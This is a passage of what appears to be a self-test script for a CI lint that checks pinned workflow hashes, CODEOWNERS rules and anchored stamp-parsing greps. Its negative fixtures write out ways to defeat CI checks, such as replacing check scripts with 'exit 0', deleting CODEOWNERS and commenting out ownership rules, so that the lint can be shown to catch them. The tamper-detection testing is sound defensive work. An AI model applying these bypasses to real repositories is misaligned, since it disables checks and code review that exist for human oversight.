    cases.append(('G2', 'FAIL', 'lint_ci.sh and lint_ci_selftest.sh replaced by exit 0, workflow untouched',
                  '#!/usr/bin/env bash\nexit 0\n', '#!/usr/bin/env bash\nexit 0\n', gold_src, wf))
    cases.append(('G4', 'FAIL', 'ci_golden.json edited (trailing newline), workflow untouched',
                  lint_src, selftest_src, gold_src + '\n', wf))
    old, new = G3_EDIT[base]
    g_new = rep(gold_src, old, new)
    w_new = rep(wf, 'run: ' + old + '\n', 'run: ' + new + '\n')
    gold_sha = sha(g_new)
    w_new = re.sub(r'^(\s*)[0-9a-f]{64}(  \S*\.github/scripts/ci_golden\.json)$',
                   lambda m: m.group(1) + gold_sha + m.group(2), w_new, flags=re.M)
    cases.append(('G3', 'PASS', 'golden and workflow edited together (gotest -v), ci_golden hash updated (change control)',
                  lint_src, selftest_src, g_new, w_new))
    for cid, expect, desc, l_txt, s_txt, g_txt, w_txt in cases:
        ws = os.path.join(out, cid + '-' + base, 'ws')
        sd = os.path.join(ws, prefix + '.github', 'scripts')
        wd = os.path.join(ws, prefix + '.github', 'workflows')
        os.makedirs(sd)
        os.makedirs(wd)
        with open(os.path.join(ws, prefix + '.github', 'CODEOWNERS'), 'w', encoding='utf-8', newline='') as fh:
            fh.write(co_src)
        for name, txt in (('lint_ci.sh', l_txt), ('lint_ci_selftest.sh', s_txt), ('ci_golden.json', g_txt)):
            with open(os.path.join(sd, name), 'w', encoding='utf-8', newline='') as fh:
                fh.write(txt)
        wpath = os.path.join(wd, base)
        with open(wpath, 'w', encoding='utf-8', newline='') as fh:
            fh.write(w_txt)
        pin_lines = [ln.strip() for ln in w_txt.split('\n') if PIN_RE.match(ln.strip())]
        if len(pin_lines) != 3:
            raise SystemExit(f'{cid}: expected 3 pinned lines in {base}, found {len(pin_lines)}')
        with open(os.path.join(ws, 'shalines.txt'), 'w', encoding='utf-8', newline='\n') as fh:
            fh.write('\n'.join(pin_lines) + '\n')
        rows.append((cid + '-' + base[:3], expect, 'ci', wpath, ws, desc))

with open(os.path.join(out, 'manifest.tsv'), 'w', encoding='utf-8') as fh:
    for mid, expect, kind, p, ws, desc in rows:
        fh.write(f'{mid}\t{expect}\t{kind}\t{p}\t{ws}\t{desc}\n')
PY

K_WF=knirvserver-tests.yml
total=0
bad=0
printf '%-14s %-6s %-4s %-7s %s\n' ID EXPECT RC VERDICT "DESCRIPTION :: first line of lint output"
while IFS="$(printf '\t')" read -r id expect kind path ws desc; do
  total=$((total + 1))
  if [ "$kind" = ci ]; then
    scripts="$(dirname "$(dirname "$path")")/scripts"
    out=$( (cd "$ws" && sha256sum -c - < "$ws/shalines.txt") 2>&1 )
    rc=$?
    if [ "$rc" -eq 0 ]; then
      out2=$(bash "$scripts/lint_ci.sh" "$path" 2>&1)
      rc2=$?
      out="$out
$out2"
      if [ "$rc2" -ne 0 ]; then rc=$rc2; fi
    fi
    if [ "$expect" = PASS ]; then
      if [ "$rc" -eq 0 ]; then verdict=ok; else verdict=BAD; fi
    else
      if [ "$rc" -ne 0 ]; then verdict=ok; else verdict=BAD; fi
    fi
  else
    out=$(bash "$lint" "$path" 2>&1)
    rc=$?
    if [ "$expect" = PASS ]; then
      if [ "$rc" -eq 0 ]; then verdict=ok; else verdict=BAD; fi
    else
      case "$out" in
        *"FAIL ["*) hit=1 ;;
        *) hit=0 ;;
      esac
      if [ "$rc" -eq 1 ] && [ "$hit" -eq 1 ]; then verdict=ok; else verdict=BAD; fi
    fi
  fi
  if [ "$verdict" = BAD ]; then bad=$((bad + 1)); fi
  first=$(printf '%s' "$out" | head -n 1)
  printf '%-14s %-6s %-4s %-7s %s :: %s\n' "$id" "$expect" "$rc" "$verdict" "$desc" "$first"
done < "$tmp/manifest.tsv"

# CODEOWNERS cases (CO*): the lint runs inside a copy of the .github tree (scripts, one workflow,
# CODEOWNERS) in $tmp, so the live files are never changed. Each case edits only the copy.
co_wf=""
for b in knirvserver-tests.yml advisoryingest-race.yml; do
  if [ -z "$co_wf" ] && [ -f "$wfdir/$b" ]; then co_wf=$b; fi
done
if [ -n "$co_wf" ]; then
  co_case() { # id expect description shell-snippet-run-in-the-copy
    d="$tmp/co_$1"
    rm -rf "$d"
    mkdir -p "$d/.github/workflows"
    cp -r "$here" "$d/.github/scripts"
    cp "$wfdir/$co_wf" "$d/.github/workflows/$co_wf"
    cp "$here/../CODEOWNERS" "$d/.github/CODEOWNERS"
    out=$( (cd "$d" && eval "$4" && bash .github/scripts/lint_ci.sh ".github/workflows/$co_wf") 2>&1 )
    rc=$?
    total=$((total + 1))
    if [ "$2" = PASS ]; then
      if [ "$rc" -eq 0 ]; then verdict=ok; else verdict=BAD; fi
    else
      case "$out" in
        *"FAIL ["*) hit=1 ;;
        *) hit=0 ;;
      esac
      if [ "$rc" -eq 1 ] && [ "$hit" -eq 1 ]; then verdict=ok; else verdict=BAD; fi
    fi
    if [ "$verdict" = BAD ]; then bad=$((bad + 1)); fi
    first=$(printf '%s' "$out" | grep -m1 'FAIL' || printf '%s' "$out" | head -n 1)
    printf '%-14s %-6s %-4s %-7s %s :: %s\n' "$1" "$2" "$rc" "$verdict" "$3" "$first"
  }
  co_case CO1 PASS 'live CODEOWNERS copy (control)' 'true'
  co_case CO2 FAIL 'CODEOWNERS missing' 'rm -f .github/CODEOWNERS'
  co_case CO3 FAIL 'scripts rule removed' "sed -i '\\|^/\\.github/scripts/|d' .github/CODEOWNERS"
  co_case CO4 FAIL 'workflows rule commented out' "sed -i 's|^/\\.github/workflows/|# /.github/workflows/|' .github/CODEOWNERS"
  co_case CO5 FAIL 'CODEOWNERS self-rule has no owner' "sed -i 's|^/\\.github/CODEOWNERS.*|/.github/CODEOWNERS|' .github/CODEOWNERS"
fi
# STAMP-PARSE cases (S7..S11, DIRECT_CIConfigPinSHAs): the wasm step's Version and Digest greps in
# knirvserver-tests.yml must read only the constant LINE of the stamp. The regexes are taken from the
# LIVE workflow and run on fixtures. S7 control reads a real stamp; S8/S9 (XDigest constant, commented
# Digest line) must read NOTHING (the step then fails closed). S10/S11 are controls: the same fixtures
# with the anchor removed must read the decoy, which shows the fixture discriminates.
if [ -f "$wfdir/$K_WF" ]; then
  python3 -I - "$wfdir/$K_WF" "$tmp" <<'PYSTAMP'
import re, subprocess, sys, os
wf, tmp = sys.argv[1], sys.argv[2]
t = open(wf, encoding='utf-8', newline='').read()
dm = re.search(r"stamped=\$\(grep -oP '(.*?)' \"\$stamp\"(?: \|\| true)?\)", t)
vm = re.search(r"version=\$\(grep -oP '(.*?)' \"\$stamp\"\)", t)
if not dm or not vm:
    print('STAMP FAIL: cannot read the Digest/Version grep patterns from the live workflow')
    sys.exit(2)
dpat, vpat = dm.group(1), vm.group(1)
if '^' not in dpat or '^' not in vpat:
    print('STAMP FAIL: live Digest/Version patterns are not anchored: %r %r' % (dpat, vpat))
    sys.exit(2)
dpat_unanch = dpat.replace('^\\s*', '', 1)
GOOD_DIG = 'ab' * 32
DECOY = 'cd' * 32
fx = os.path.join(tmp, 'stamp_fixture.go')


def grep_out(pat, text):
    with open(fx, 'w', encoding='utf-8', newline='') as fh:
        fh.write(text)
    r = subprocess.run(['grep', '-oP', pat, fx], capture_output=True, text=True)
    return r.stdout.strip()


GOOD = '\tVersion = "0.2.2"\n\tDigest = "%s"\n' % GOOD_DIG
cases = [
    ('S7', 'PASS', 'stamp constants read (control)', GOOD, dpat, GOOD_DIG),
    ('S8', 'FAIL', 'XDigest constant only (no Digest line) reads nothing', '\tXDigest = "%s"\n' % DECOY, dpat, ''),
    ('S9', 'FAIL', 'commented Digest line only reads nothing', '\t// Digest = "%s"\n' % DECOY, dpat, ''),
    ('S10', 'CONTROL', 'unanchored pattern reads the XDigest decoy', '\tXDigest = "%s"\n' % DECOY, dpat_unanch, DECOY),
    ('S11', 'CONTROL', 'unanchored pattern reads the commented decoy', '\t// Digest = "%s"\n' % DECOY, dpat_unanch, DECOY),
]
bad = 0
print('STAMP cases:')
for cid, expect, desc, text, pat, want in cases:
    got = grep_out(pat, text)
    ok = got == want
    if not ok:
        bad += 1
    print('%-4s %-8s %-4s %s :: read=%r' % (cid, expect, 'ok' if ok else 'BAD', desc, got))
print('STAMP: %d cases, %d unexpected' % (len(cases), bad))
sys.exit(bad)
PYSTAMP
  stamp_rc=$?
  total=$((total + 5))
  bad=$((bad + stamp_rc))
fi
echo "SELFTEST: $total cases, $bad unexpected"
if [ "$total" -lt 1 ] || [ "$bad" -ne 0 ]; then
  echo "SELFTEST FAIL" >&2
  exit 1
fi
echo "SELFTEST PASS"
exit 0
